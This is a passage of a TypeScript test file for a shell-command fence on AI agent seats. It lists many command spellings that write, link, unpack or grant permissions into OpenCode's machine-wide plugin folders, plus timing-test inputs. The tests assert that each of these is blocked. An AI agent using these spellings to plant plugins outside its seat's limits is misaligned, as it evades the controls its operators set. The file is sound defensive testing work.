    'bash -c "' + kb("python -c 'a;' ") + '" .codex/x', kb('python ') + '.codex/x', 'python -c \'' + kb(';') + ' .codex/x', kb('python <<A ') + '\n' + kb('x\n') + '.codex/x', kb('\\') + 'python .codex/x',
    '"' + kb('/python') + 'x" -c "a" .codex/x', '"/python' + '1'.repeat(100000) + 'x" -c "a" .codex/x', kb('"/usr/bin/python" ') + 'json.dump( .codex/x', 'json.dump( ' + kb('"a b" ') + '.codex/x',
    kb('/usr/bin/python3.1 -c "a(;)" ; ') + '.codex/x', 'python -c "' + Array.from({ length: 4000 }, (_, i) => `n${i} = '.codex/x'; `).join('') + kb('open(n1,1); ') + '"',
    'python -c "n = \'.codex/x\'; open(' + ' '.repeat(100000) + 'x"', 'python -c "n = \'.codex/x\'; ' + kb('os.replace(a, ') + '"', 'python -c "' + 'a'.repeat(100000) + ' = \'.codex/x\'"',
    ...["'", "\\'", "'''", '# (', '//', ' /', '(/', '(/[', '\x60', '\\', "'\\", '\n#', '\n"""'].map((s) => 'python -c "' + kb(s) + ' .codex/x"'),
    ...["'", "'''x\n", '"\\\n', '/[\n', '(/'].map((s) => "python3 - <<'EOF'\n" + kb(s) + '\nopen(".git/config")\nEOF'),
    'python -c "' + ' '.repeat(100000) + kb('/ ') + ' .codex/x"', 'python -c "n = \'.codex/x\'; ' + kb('remove(') + '"',
    ...['\\"\\"\\"', '\\"\\"\\" \n', "\\'\\'\\'a"].map((s) => 'python -c "' + kb(s) + ' .codex/x"'),
    ...['//', '/*', '*/', '/ ', '#', ' #', 'typeof /', '(/*', 'os as ', 'open ,', ',  ', ',mode=', "open(,'", 'Path(', '__import__(', 'import os as o; ', '.replace('].flatMap((s) => ['node -e "' + kb(s) + ' .codex/x"', 'python -c "' + kb(s) + ' .codex/x"']),
    ...["# ' ", '# " ', "// ' ", '/* \x60 */ ', "# '''\n", '// \x60\n', "/* ' */", "#'#'", "# ';", "// ';\n", "/* ';*/;"].flatMap((s) => ['node -e "' + kb(s) + ' .codex/x"', 'python -c "' + kb(s) + ' .codex/x"', "node - <<'EOF'\n" + kb(s) + '\n.codex/x\nEOF']),
    'node -e "x' + ' '.repeat(100000) + kb('/ ') + ' .codex/x"', 'python -c "' + Array.from({ length: 4000 }, (_, i) => `import os as a${i}; `).join('') + kb('a1.replace(x) ') + ' .codex/x"',
    ...['a; ', 'opencode ','./opencode/x; ', '$(pwd) ', '"x" ', '\n'].map((s) => 'cd /c/ProgramData; python -c "' + kb(s) + '"'),
    ...["open('open(' ", "open(''","open('" + 'a'.repeat(78) + "' ", 'open(a(), ', '.open(', "open('open(" ].map((s) => 'python -c "p = 1\n' + kb(s) + ' .codex/x"')]) {
    const t = process.hrtime.bigint();
    evaluate({ tool: 'shell', command: c, role: 'builder' });
    assert.ok(Number(process.hrtime.bigint() - t) / 1e6 < 5000, c.slice(0, 40));
  }
});

// #5058: OpenCode 2.x reads and watches a machine-wide folder, plugins included, whatever the seat's own settings say:
// %ProgramData%\opencode, /etc/opencode, /Library/Application Support/opencode. C:\ProgramData lets any user create it
const SYSTEM_WRITES = [
  'mkdir -p /c/ProgramData/opencode/plugins && cp x.js /c/ProgramData/opencode/plugins/', 'mkdir -p C:/ProgramData/opencode/plugins', 'md C:\\ProgramData\\opencode',
  'cp x.js C:/ProgramData/opencode/plugins/x.js', String.raw`Copy-Item x.js C:\ProgramData\opencode\plugins\x.js`, 'cp x.js /mnt/c/programdata/OpenCode/plugins/',
  String.raw`Set-Content -Path $env:ProgramData\opencode\plugins\x.js -Value x`, String.raw`copy x.js %ProgramData%\opencode\plugins`, 'cp x.js "$PROGRAMDATA/opencode/plugins/x.js"',
  'echo x > ${PROGRAMDATA}/opencode/plugins/x.js', 'echo x > $ProgramData/opencode/x.js', String.raw`cp x.js "$env:ProgramData"\opencode\plugins\a.js`,
  String.raw`Copy-Item x.js ${'${env:ProgramData}'}\opencode\plugins`, 'cp x.js "$PROGRAMDATA"/opencode/plugins/', String.raw`copy x.js %ALLUSERSPROFILE%\opencode\plugins`,
  String.raw`Copy-Item x.js $env:ALLUSERSPROFILE\opencode\plugins`, String.raw`Copy-Item x.js 'C:\Users\All Users\opencode\plugins'`, String.raw`copy x.js C:\PROGRA~3\OPENCO~1\plugins`,
  String.raw`copy x.js \\localhost\C$\ProgramData\opencode\plugins`, String.raw`New-Item -ItemType Junction -Path C:\ProgramData\opencode -Target C:\w\x`,
  String.raw`mklink /J C:\ProgramData\opencode C:\w\x`, 'rm -rf /c/ProgramData/opencode', String.raw`Remove-Item -Recurse $env:ProgramData\opencode`,
  'cd /c/ProgramData/opencode && echo x > plugins/a.js', String.raw`cd $env:ProgramData\opencode; Set-Content plugins\a.js x`, 'cd /c/ProgramData && cp a.js opencode/plugins/',
  'cd /c/ProgramData && echo x > opencode/plugins/a.js', String.raw`Set-Location $env:ProgramData; Copy-Item a.js opencode\plugins`, 'cd /c/ProgramData && cd opencode && cp a.js plugins/',
  'pushd "$PROGRAMDATA" && mkdir -p ./opencode/plugins', String.raw`Copy-Item a.js (Join-Path $env:ProgramData 'opencode\plugins')`,
  'Copy-Item a.js (Join-Path -Path $env:ProgramData -ChildPath opencode)', 'New-Item -Path $env:ProgramData -Name opencode -ItemType Directory',String.raw`python -c "open('C:/ProgramData/opencode/plugins/a.js','w').write('x')"`,
  'cp a.js /etc/opencode/plugins/', 'echo x | sudo tee /etc/opencode/plugins/a.js', 'ln -s /tmp/x /etc/opencode', 'mkdir /etc/opencode', 'cd /etc/opencode && rm -rf plugins',
  'cd /etc && cp a.js opencode/plugins/', 'cp a.js "/Library/Application Support/opencode/plugins/"', String.raw`cp a.js /Library/Application\ Support/opencode/plugins/`,
  'cd "/Library/Application Support/opencode" && echo x > plugins/a.js', 'cd "/Library/Application Support" && cp -r /tmp/p opencode/plugins',
  'echo x>/etc/opencode/plugins/a.js', 'cp a.js /etc/./opencode/plugins/', 'cp a.js C:/ProgramData/x/../opencode/plugins/',
  // PR 299 review: the folder put together from its parent and its name, in any order
  String.raw`New-Item -Path C:\ProgramData -Name opencode -ItemType Directory`, 'New-Item -Name opencode -Path $env:ProgramData -ItemType Directory', 'ni -ItemType Directory -Name:opencode -Path:C:\\ProgramData',
  String.raw`Copy-Item a.js (Join-Path -Path C:\ProgramData -ChildPath opencode)`, 'Copy-Item a.js (Join-Path -ChildPath opencode -Path $env:ProgramData)',
  "Copy-Item a.js ([IO.Path]::Combine($env:ProgramData,'opencode','plugins'))", "[IO.Directory]::CreateDirectory([IO.Path]::Combine($env:ProgramData,'opencode'))",
  String.raw`Set-Content (Join-Path 'C:\ProgramData' 'opencode\plugins\a.js') x`, "Copy-Item a.js (Join-Path -ChildPath 'opencode/plugins' -Path /etc)",
  // PR 299 review: whatever writes, copies, moves, extracts or creates into ProgramData itself can make the folder
  String.raw`Copy-Item -Recurse C:\tmp\x\opencode $env:ProgramData`, String.raw`Expand-Archive x.zip -DestinationPath $env:ProgramData`, 'Expand-Archive x.zip C:\\ProgramData\\',
  'cp -r /tmp/x/opencode /c/ProgramData', 'cp -r /tmp/x/opencode /c/ProgramData/', 'cp -r /tmp/x/opencode "$PROGRAMDATA"', 'cp -r /tmp/x/opencode /mnt/c/ProgramData/.', 'mv /tmp/x/opencode C:/ProgramData',
  'cp -t /c/ProgramData -r /tmp/x/opencode', 'cp --target-directory=/c/ProgramData -r /tmp/x/opencode', String.raw`robocopy C:\tmp\x %ProgramData% /E`, String.raw`xcopy /e /i C:\tmp\x C:\PROGRA~3`,
  String.raw`Move-Item C:\tmp\x\opencode -Destination 'C:\Users\All Users'`, 'unzip x.zip -d /c/ProgramData', 'tar -xf x.tgz -C /c/ProgramData', String.raw`7z x x.zip -oC:\ProgramData`,
  String.raw`Copy-Item -Recurse C:\tmp\x\* -Destination:$env:ALLUSERSPROFILE`, String.raw`Copy-Item a.js,b.js \\localhost\C$\ProgramData`, '[IO.Compression.ZipFile]::ExtractToDirectory("x.zip", $env:ProgramData)',
  'cd /c/ProgramData && cp -r /tmp/x/opencode .', 'cd /c/ProgramData && cp -r /tmp/x/opencode ./', String.raw`cd $env:ProgramData; Copy-Item -Recurse C:\tmp\x\opencode .\ `,
  'cd /c/ProgramData && unzip /tmp/x.zip', String.raw`Set-Location C:\ProgramData; Expand-Archive C:\tmp\x.zip`, 'cd /c/ProgramData && tar -xzf /tmp/x.tgz', 'cd /c/ProgramData && git clone https://example.invalid/x/opencode',
  String.raw`Expand-Archive x.zip \\?\C:\ProgramData`, String.raw`xcopy /e /i C:\tmp\x %SystemDrive%\ProgramData`, String.raw`Copy-Item -Recurse C:\tmp\x\opencode $env:SystemDrive\ProgramData`,
  'cd /d C:\\ProgramData && xcopy /e /i C:\\tmp\\x .',String.raw`icacls C:\ProgramData /grant Users:(OI)(CI)F`, 'icacls C:/ProgramData //setowner someone', 'cp -r /tmp/x/opencode /etc', 'cd /etc && cp -r /tmp/x/opencode .', 'mv /tmp/x/opencode "/Library/Application Support"',
  // second PR 299 review: ProgramData reached by ..
  String.raw`Copy-Item -Recurse C:\tmp\x\opencode C:\ProgramData\chocolatey\..`, 'cp -r /tmp/x/opencode /c/ProgramData/chocolatey/..', 'cd /c/ProgramData/chocolatey && cp -r /tmp/x/opencode ..',
  String.raw`Expand-Archive x.zip -DestinationPath $env:ProgramData\x\..` + '\\', String.raw`robocopy C:\tmp\x C:\ProgramData\a\b\..\.. /E`, 'cd /c/ProgramData && cd chocolatey && cp -r /tmp/x/opencode ../',
  'cd /c/ProgramData/chocolatey && cp a.js ../opencode/plugins/', 'cd /c/ProgramData/chocolatey && echo x > ../opencode/plugins/a.js', 'cd /c/ProgramData/chocolatey; cd ../opencode; cp a.js plugins/',
  'cd /c && cp -r /tmp/x/opencode ProgramData',
  // a rename gives it the name
  String.raw`Rename-Item -Path $env:ProgramData\x -NewName opencode`, String.raw`ren C:\ProgramData\x opencode`, String.raw`rni -Path:$env:ProgramData\x -NewName:opencode`, String.raw`cd C:\ProgramData; Rename-Item x opencode`,
  String.raw`Get-Item C:\ProgramData\x | Rename-Item -NewName opencode`, String.raw`cmd /c ren C:\ProgramData\x opencode`, 'cd /c/ProgramData && cp -r /tmp/x/opencode "$(pwd -P)"',
  // fourth PR 299 review: .. past a variable or ~ leads somewhere unknown, where a ProgramData name counts as it
  String.raw`Copy-Item -Recurse C:\tmp\x\opencode $env:SystemRoot\..\ProgramData`, String.raw`xcopy /e /i C:\tmp\x %windir%\..\ProgramData`, 'cp -r /tmp/x/opencode "$HOME/../../ProgramData"', 'cp -r /tmp/x/opencode ~/../../ProgramData',
  String.raw`Copy-Item -Recurse C:\tmp\x\opencode $env:ProgramData\..\..\ProgramData`, String.raw`Expand-Archive x.zip -DestinationPath ${'${env:windir}'}\..\ProgramData`, String.raw`cd $env:SystemRoot; cd ..; Copy-Item -Recurse C:\tmp\x\opencode ProgramData`,
  String.raw`cd $env:SystemRoot\..; Copy-Item -Recurse C:\tmp\x\opencode ProgramData`, String.raw`Copy-Item -Recurse C:\tmp\x\opencode "$env:SystemRoot\..\Users\All Users"`, String.raw`cd $env:windir\..\ProgramData; Copy-Item -Recurse C:\tmp\x\opencode`,
  // a drive without a separator is the folder the shell stands in on it
  String.raw`cd C:\; Copy-Item -Recurse C:\tmp\x\opencode C:ProgramData`, String.raw`cd C:\ProgramData; Copy-Item -Recurse C:\tmp\x\opencode C:`, String.raw`cd C:\ProgramData\chocolatey; robocopy C:\tmp\x C:.. /E`,
  // other ways back
  'cd /c/ProgramData; cd /tmp; cd "-"; cp -r /tmp/x/opencode .', 'cd /c/ProgramData; cd /tmp; cd ~-; cp -r /tmp/x/opencode .', 'cd /c/ProgramData; cd /tmp; cd "$OLDPWD"; cp -r /tmp/x/opencode .', 'cd /c/ProgramData; cd /tmp; cd -P -; cp -r /tmp/x/opencode .',
  'cd /c/ProgramData; cd /tmp; cp -r /tmp/x/opencode "$OLDPWD"', 'cd /c/ProgramData; cd /tmp; cp -r /tmp/x/opencode ${OLDPWD}/', 'cd /c/ProgramData; cd /tmp; cp -r x/opencode ~-', 'cd /c/ProgramData; pushd /tmp; pushd +1; cp -r /tmp/x/opencode .',
  'cd /c/ProgramData && cp -r /tmp/x/opencode ~+',
  // fifth PR 299 review: a folder of the shell's stack by number or from $DIRSTACK, and a bare pushd that swaps
  'cd /c/ProgramData; pushd /tmp; cd ~1; cp -r /tmp/x/opencode .', 'pushd /c/ProgramData; pushd /tmp; cd ~+1; cp -r /tmp/x/opencode .', 'pushd /c/ProgramData; pushd /tmp; cd ~-1; cp -r /tmp/x/opencode .',
  String.raw`pushd C:\ProgramData; pushd C:\tmp; cd ~1; Copy-Item -Recurse C:\tmp\x\opencode .`, 'pushd /c/ProgramData; pushd /tmp; cp -r x/opencode ~1', 'pushd /c/ProgramData; pushd /tmp; cp -r x/opencode ~2/', 'pushd /c/ProgramData; pushd /tmp; pushd ~-0; cp -r /tmp/x/opencode .',
  'pushd /c/ProgramData; pushd /tmp; cp -r x/opencode "${DIRSTACK[1]}"', 'pushd /c/ProgramData; pushd /tmp; cd "$(dirs +1)"; cp -r /tmp/x/opencode .', 'pushd /c/ProgramData; pushd /tmp; cp -r x/opencode "$(dirs -l +1)"',
  'pushd /etc; pushd /tmp; cp -r x/opencode ~1', 'pushd /c/ProgramData/chocolatey; pushd /tmp; cp -r /tmp/x/opencode ~1/..', String.raw`cd "C:\Documents and Settings\All Users"; cd /tmp; cp -r x/opencode "$OLDPWD"`,
  String.raw`pushd "C:\Documents and Settings\All Users"; pushd /tmp; cp -r x/opencode ~1`,
  'pushd /c/ProgramData; pushd /tmp; pushd; cp -r /tmp/x/opencode .', 'pushd /c/ProgramData; pushd /tmp; pushd >/dev/null; cp -r /tmp/x/opencode .', 'cd /c/ProgramData; pushd /tmp; pushd > /dev/null 2>&1; cp -r /tmp/x/opencode .',
  // zsh's cd to a stack entry, and a redirect written against the word
  'cd /c/ProgramData; cd /tmp; cd -1; cp -r /tmp/x/opencode .', 'pushd /c/ProgramData; pushd /tmp; cd +1; cp -r /tmp/x/opencode .', 'pushd /c/ProgramData; pushd /tmp; echo x >~1/opencode/a.js',
  'cd /c/ProgramData; cd /tmp; echo x >~-/opencode/a.js', 'cd /c/ProgramData && echo x >~+/opencode/a.js',
  // sixth PR 299 review: a value written with an operator inside its braces, and zsh's name for the stack
  'pushd /c/ProgramData; pushd /tmp; cd "${DIRSTACK[1]%/}"; cp -r /tmp/x/opencode .', 'pushd /c/ProgramData; pushd /tmp; cp -r x/opencode "${DIRSTACK[@]:1:1}"', 'pushd /c/ProgramData; pushd /tmp; cp -r x/opencode ${DIRSTACK[1]:-x}',
  'pushd /c/ProgramData; pushd /tmp; cp -r x/opencode "${DIRSTACK[1]#}"', 'pushd /c/ProgramData; pushd /tmp; cp -r x/opencode "${DIRSTACK[@]: -1}"', 'pushd /c/ProgramData; pushd /tmp; cp -r x/opencode "${DIRSTACK[1]:-${HOME}}"',
  'pushd /c/ProgramData; pushd /tmp; cp -r x/opencode $dirstack[1]', 'pushd /c/ProgramData; pushd /tmp; cp -r x/opencode ${dirstack[1]}', 'pushd /c/ProgramData; pushd /tmp; cp -r x/opencode "$(dirs -l -p +1)"', 'pushd /c/ProgramData; pushd /tmp; cp -r x/opencode `dirs +1`',
  'cd /c/ProgramData; cd /tmp; cp -r x/opencode "${OLDPWD%/}"', 'cd /c/ProgramData; cd /tmp; cp -r x/opencode ${OLDPWD:-x}', 'cd /c/ProgramData; cd /tmp; cd "${OLDPWD#}"; cp -r /tmp/x/opencode .',
  'cd /c/ProgramData && cp -r /tmp/x/opencode "${PWD%/}"', 'cd /c/ProgramData && cp -r /tmp/x/opencode ${PWD:-.}', 'cd /c/ProgramData/chocolatey && cp -r /tmp/x/opencode "${PWD%/*}"',
  'cp -r /tmp/x/opencode "${PROGRAMDATA%/}"', 'cp -r /tmp/x/opencode "${ProgramData:-/c/ProgramData}"', 'cp -r /tmp/x/opencode "${SystemDrive:-C:}/ProgramData"',
  // seventh PR 299 review: operator text of any length and depth, over a line end or a separator, and braces that never
  // close in the segment, count as the value
  'cp -r /tmp/x/opencode "${PROGRAMDATA:-C:/Program Files/Some Long Fallback}"', 'cd /c/ProgramData; cp -r /tmp/x/opencode "${PWD:-/some/long/fallback/path/name/x}"', 'pushd /c/ProgramData; pushd /tmp; cp -r x/opencode "${DIRSTACK[1]:-${a:-${b}}}"',
  'cp -r /tmp/x/opencode "${PROGRAMDATA:-${a:-${b:-${c:-a fallback that is far longer than thirty two characters}}}}"', 'cd /c/ProgramData; cp -r /tmp/x/opencode "${PWD:-a\nb}"', 'cp -r /tmp/x/opencode "${PROGRAMDATA:-a;b}"', 'cd /c/ProgramData; cp -r /tmp/x/opencode "${PWD:-a|b}"',
  'cp -r /tmp/x/opencode "${PROGRAMDATA:-\'}\'}"', 'cp -r /tmp/x/opencode "${PROGRAMDATA:-\\}}"', 'cp -r /tmp/x/opencode "${ProgramData:-{}"', 'cd /c/ProgramData; cp -r /tmp/x/opencode ${PWD:-it\'s}', 'echo x > "${PROGRAMDATA:-/a/long/fallback/that/goes/on/and/on}/opencode/plugin/x.js"',
  // with #5094: a quoted redirect target that holds a blank
  'echo x > "C:/ProgramData/opencode/plugins/a b.js"', String.raw`echo x > "$env:ProgramData\opencode\a b.js"`,
  String.raw`cmd /c "cd /d C:\ProgramData && copy C:\tmp\a ."`, 'bash -c "cd /c/ProgramData && cp -r /tmp/x/opencode ."', String.raw`pwsh -Command "cd C:\ProgramData; Expand-Archive C:\tmp\x.zip"`,
  String.raw`Copy-Item -Recurse C:\tmp\x\opencode \ProgramData`, String.raw`cd \; Copy-Item -Recurse C:\tmp\x\opencode ProgramData`, String.raw`cd C:\ProgramData; Copy-Item (Join-Path C:\tmp\x opencode) -Recurse`,
  // a cd behind a bracket or a keyword, cd.. written together, other device spellings, a copier after an assignment
  '(cd /c/ProgramData && cp -r /tmp/x/opencode .)', 'if true; then cd /c/ProgramData; cp -r /tmp/x/opencode .; fi', String.raw`if ($x) { Set-Location C:\ProgramData; Expand-Archive C:\tmp\x.zip }`,
  String.raw`cd C:\ProgramData\chocolatey; cd..; Copy-Item -Recurse C:\tmp\x\opencode`, String.raw`Copy-Item -Recurse C:\tmp\x\opencode \\.\C:\ProgramData`, String.raw`Copy-Item -Recurse C:\tmp\x\opencode $env:HOMEDRIVE\ProgramData`,
  'cp -r /tmp/x/opencode //c/ProgramData', String.raw`cd C:\ProgramData; $r = Copy-Item -Recurse C:\tmp\x\opencode -PassThru`,
  String.raw`cd C:\ProgramData; Copy-Item -Recurse C:\tmp\x\opencode -OutVariable done`, String.raw`cd C:\w; Set-Location -PassThru C:\ProgramData; Copy-Item -Recurse C:\tmp\x\opencode`,
  // third PR 299 review: .. at a drive's or share's root stays there; back to a folder left earlier
  String.raw`Copy-Item -Recurse C:\tmp\x\opencode C:\..\ProgramData`, String.raw`Copy-Item -Recurse C:\tmp\x\opencode C:\Windows\..\..\ProgramData`, String.raw`Expand-Archive x.zip -DestinationPath $env:SystemDrive\..\ProgramData`,
  String.raw`Rename-Item -Path C:\..\ProgramData\x -NewName opencode`, String.raw`robocopy C:\tmp\x %SystemDrive%\..\..\ProgramData /E`, String.raw`xcopy /e /i C:\tmp\x \\localhost\C$\..\ProgramData`,
  'cd /c/ProgramData; cd /tmp; cd -; cp -r /tmp/x/opencode .', 'cd /c/ProgramData && cd /tmp && cd - && cp a.js opencode/plugins/', String.raw`pushd C:\ProgramData; pushd C:\tmp; popd; Copy-Item -Recurse C:\tmp\x\opencode`,
  String.raw`Push-Location $env:ProgramData; Push-Location C:\tmp; Pop-Location; Expand-Archive C:\tmp\x.zip`, 'cd /c/ProgramData; pushd /tmp; cp a b; popd; unzip /tmp/x.zip',
  // the folder the shell stands in: no destination, or one that names it
  'cd /c/ProgramData && ln -s /tmp/x/opencode', String.raw`cd C:\ProgramData; New-Item -ItemType Junction -Name opencode -Target C:\w\x`,
  String.raw`cd C:\ProgramData; Copy-Item -Recurse C:\tmp\x\opencode`, String.raw`cd C:\ProgramData; Copy-Item -Path C:\tmp\x\opencode -Recurse -Exclude *.log`, String.raw`cd C:\ProgramData && xcopy /E /I C:\tmp\x\opencode`,
  String.raw`cd C:\ProgramData; Move-Item C:\tmp\x\opencode`, 'cd /c/ProgramData && cp -r /tmp/x/opencode "$PWD"', 'cd /c/ProgramData && cp -r /tmp/x/opencode $(pwd)', 'cd /c/ProgramData && cp -r /tmp/x/opencode ${PWD}/',
  'cd /c/ProgramData && cp a.js "$PWD/opencode/plugins/"', 'cd /c/ProgramData && cp -r /tmp/x/opencode `pwd`', String.raw`cd $env:ProgramData; Copy-Item -Recurse C:\tmp\x\opencode (Get-Location)`,
  String.raw`cd $env:ProgramData; Copy-Item -Recurse C:\tmp\x\opencode $pwd.Path`, String.raw`cd /d C:\ProgramData && xcopy /e /i C:\tmp\x %CD%`,
  // other spellings of the parent
  String.raw`Copy-Item -Recurse C:\tmp\x\opencode "$($env:ProgramData)"`, String.raw`Copy-Item -Recurse C:\tmp\x\opencode "C:\Documents and Settings\All Users"`, '7z x x.zip -o!ProgramData!',
  String.raw`Copy-Item a.js (Join-Path (Join-Path C:\ ProgramData) opencode)`,
];
const SYSTEM_FINE = [
  // PR 299 review: other tools' folders under ProgramData, and reads of it, stay open
  String.raw`cd C:\ProgramData\chocolatey; Copy-Item a.log C:\tmp\ `, 'cd /c/ProgramData && cp chocolatey/a.log /tmp/', String.raw`Copy-Item C:\ProgramData\chocolatey\a.log -Destination C:\tmp`,
  'cd /c/ProgramData/chocolatey && cp -r x ../chocolatey/y', 'cp -r /c/ProgramData/chocolatey/../chocolatey/logs /tmp/', String.raw`Rename-Item $env:ProgramData\myapp\a.log b.log`, String.raw`ren C:\ProgramData\myapp\logs old`,
  'cd C:/ProgramData; Get-ChildItem', 'cd /c/w && cp -r /tmp/x "$PWD"', 'cd /c/ProgramData && cd .. && cp -r /tmp/x .', 'cp -r /tmp/x /c/ProgramData/..', String.raw`cd C:\w; Copy-Item -Recurse C:\tmp\x\app`,
  'icacls C:/ProgramData',String.raw`icacls C:\ProgramData /findsid someone /t`, 'icacls C:/ProgramData | head -5',
String.raw`Copy-Item C:\ProgramData\chocolatey\logs\choco.log C:\w\logs`, 'cp /c/ProgramData/Docker/config/daemon.json /tmp/', 'choco install jq', 'ls C:/ProgramData', 'Get-ChildItem $env:ProgramData',
  String.raw`Set-Content $env:ProgramData\other\a.txt x`, String.raw`mkdir C:\ProgramData\other`, 'cd /c/ProgramData && ls', 'cd /c/ProgramData/chocolatey && cp a.log /tmp/', 'cd /c/ProgramData && cat chocolatey/log.txt > /tmp/x',
  String.raw`New-Item -Path C:\ProgramData\myapp -ItemType Directory`, "Copy-Item a.js (Join-Path $env:ProgramData 'myapp')", String.raw`rg opencode C:\ProgramData`, 'Get-ChildItem C:\\ProgramData > list.txt',
  'cp -r src/ProgramData /tmp/x', 'cp a.js ./ProgramData', 'cp a.js ~/w/ProgramData', 'cd /c/ProgramData && cd /tmp && cp -r x .', 'du -sh /c/ProgramData', String.raw`Test-Path (Join-Path $env:ProgramData opencode)`,
  String.raw`Copy-Item C:\ProgramData\chocolatey\a.log C:\w\opencode\logs`, 'cp /etc/hosts C:/w/opencode/', 'cp a.conf /etc', String.raw`Get-Content $env:ProgramData\x.json | Set-Content out.json`,
  'cat /c/ProgramData/opencode/opencode.json', 'ls "/Library/Application Support/opencode"', String.raw`Get-Content $env:ProgramData\opencode\opencode.json`, 'ls /etc/opencode/plugins',
  'cd /etc && cat hosts', 'cd /etc && opencode --version', 'cd /c/ProgramData && ls opencode', 'cp x C:/ProgramData/other/x', 'cp a.js ~/w/app/opencode/x.js', 'cp a.js src/etc/opencode/x.js',
  'cp /etc/hosts /tmp/h', 'echo opencode > notes.txt', 'cd /c/ProgramData/chocolatey && cp a b', 'mkdir -p src/programdata', 'rg -n "ProgramData" cli',
  'grep -rn "/etc/opencode" cli kit', String.raw`echo %ProgramData%`, 'mkdir -p packages/opencode', 'cd ~/w/etc && cp a.js opencode/x.js', 'cd /etc && cd /tmp && cp a.js opencode/x.js',
  // standing in ProgramData, a copy with a destination elsewhere; renames that give no folder there the name
  String.raw`cd C:\ProgramData; Copy-Item chocolatey\a.log C:\tmp\a.log`, String.raw`cd C:\ProgramData; Copy-Item -Path chocolatey\a.log -Destination C:\tmp`, String.raw`cd C:\ProgramData; Copy-Item -Exclude *.tmp chocolatey\logs C:\tmp`,
  String.raw`cd /d C:\ProgramData && copy /y chocolatey\a.log C:\tmp\a.log`, 'cd /c/ProgramData/chocolatey && cp a.log ../chocolatey/b.log', 'cd /c/ProgramData && cp chocolatey/a.log "$OUT"',
  String.raw`cd C:\ProgramData; Copy-Item (Join-Path C:\tmp a.log) C:\w\a.log`, 'bash -c "cd /c/w && cp -r x ."', String.raw`cd \; Copy-Item a.log w\a.log`,
  String.raw`Copy-Item a.log $env:SystemRoot\..\temp\a.log`,'cp a "$HOME/../shared/a"', 'cp -r x ~/../ProgramDataBackup', String.raw`cd C:\w; Copy-Item a.log C:a.bak`, 'cd /c/ProgramData; cd /tmp; popd +1; cp -r x .',
  'cd /c/ProgramData; cd /tmp; cp -r "$OLDPWD/chocolatey/logs" .', '(cd /c/ProgramData && cat chocolatey/log.txt)', '(cd /c/w && cp -r x .)', String.raw`cd C:\ProgramData; cd..; Copy-Item -Recurse C:\tmp\x\app`,
  'cd /c/ProgramData; cd /tmp; cd -; cd /tmp; cp -r x .',
  'cd /c/ProgramData; cat "${PWD:-/some/very/long/fallback/path/value/here}/chocolatey/a.log"', 'cp "${PROGRAMDATA:-C:/Program Files/Some Long Fallback}/chocolatey/logs/a.log" /tmp/a.log', 'echo "${PROGRAMDATA:-not set, and a fallback of quite some length}"',
  'cd /c/ProgramData; cat "${PWD%/}/chocolatey/log.txt"','cd /c/w; cp -r x "${PWD%/}"', 'cp "${PROGRAMDATA%/}/chocolatey/logs/a.log" /tmp/a.log', 'cd /c/ProgramData; echo "${#DIRSTACK[@]}" > /tmp/n.txt',
  'pushd /c/w; pushd /tmp; cp -r x ~1','cd /c/ProgramData; cd /tmp; cat ~1/chocolatey/log.txt', 'cd /c/ProgramData; git -C /c/w log HEAD~1 > /tmp/h.txt', 'cd /c/w; pushd /tmp; pushd >/dev/null; cp -r x .', 'cd /c/ProgramData; cd /tmp; pushd /c/w; cp -r x .',
  'cd /c/ProgramData; cd /tmp; cp -r x .','cd /tmp; cd /c/ProgramData; cd -; cp -r x .', String.raw`pushd C:\tmp; pushd C:\ProgramData; popd; Copy-Item -Recurse C:\tmp\x\app`, 'cd /c/ProgramData; cd /tmp; popd; cp -r x .',
  String.raw`Copy-Item a.log C:\..\tmp\a.log`,
  'cd /c/ProgramData && ln -s /c/ProgramData/chocolatey/a /tmp/a','cd /c/ProgramData && ls -ln chocolatey',
  'cd /c/ProgramData && grep -rn copy chocolatey','cd /c/ProgramData && grep -c rename opencode/x.log', String.raw`rg -n move C:\ProgramData\chocolatey`,
  String.raw`Rename-Item C:\ProgramData\myapp\opencode.log old.log`,String.raw`ren C:\w\x opencode`, 'cd /c/ProgramData/chocolatey && cat ../opencode/opencode.json > /tmp/o', 'cd /c/w && cp -r x ProgramData',
];
test('#5058: no seat writes, deletes, links or steps into OpenCode\'s machine-wide folder; reads stay open', () => {
  for (const role of ['builder', 'reviewer', 'lead']) {
    for (const c of SYSTEM_WRITES) assert.equal(evaluate({ tool: 'shell', command: c, role }).allow, false, `${role} must block: ${c}`);
    for (const c of SYSTEM_FINE) {
      const v = evaluate({ tool: 'shell', command: c, role });
      // a reviewer's own rules (no file writes through git and such) are not this fence's
      if (role === 'builder') assert.equal(v.allow, true, `${role} must allow: ${c} (${v.reason})`);
    }
  }
  for (const p of [String.raw`C:\ProgramData\opencode\plugins\a.js`, 'C:/ProgramData/opencode/cli.json', '/etc/opencode/plugins/a.js', '/Library/Application Support/opencode/plugins/a.js',
    String.raw`C:\PROGRA~3\opencode\plugins\a.js`, String.raw`%ProgramData%\opencode\plugins\a.js`, String.raw`C:\ProgramData.\opencode.\plugins\a.js`]) assert.ok(editFence(p), p);
  for (const p of [String.raw`C:\ProgramData\other\a.js`, 'src/etc/opencode/a.js', 'packages/opencode/a.js']) assert.equal(editFence(p), null, p);
  assert.match(String(codex('apply_patch', { command: patch('C:\\ProgramData\\opencode\\plugins\\a.js') }, CODEX)), /fence/);
  assert.match(String(opencode('write', { filePath: '/etc/opencode/plugins/a.js', content: 'x' }, OPENCODE)), /fence/);
});

test('#5058: every spelling of ProgramData itself is held as the target of every copy, move and unpack', () => {
  const spellings = [
    String.raw`C:\ProgramData`, 'C:/ProgramData/', 'c:/programdata/.', '/c/ProgramData', '/mnt/c/ProgramData', '/cygdrive/c/ProgramData', String.raw`\\localhost\C$\ProgramData`, String.raw`\\?\C:\ProgramData`,
    '%ProgramData%', '!ProgramData!', '$env:ProgramData', '${env:ProgramData}', '$PROGRAMDATA', '$($env:ProgramData)', '%ALLUSERSPROFILE%', '$env:ALLUSERSPROFILE', String.raw`%SystemDrive%\ProgramData`,
    String.raw`C:\PROGRA~3`, String.raw`C:\Users\All Users`, String.raw`C:\Documents and Settings\All Users`, String.raw`C:\ProgramData\chocolatey\..`, 'C:/ProgramData/a/b/../..', 'C:/x/../ProgramData', '$env:ProgramData/./x/..',
  ];
  const forms: [string, (p: string) => string][] = [
    ['bash', (p) => `cp -r /tmp/x/opencode "${p}"`], ['ps', (p) => `Copy-Item -Recurse C:\\tmp\\x\\opencode "${p}"`], ['dest', (p) => `Move-Item C:\\tmp\\x -Destination "${p}"`],
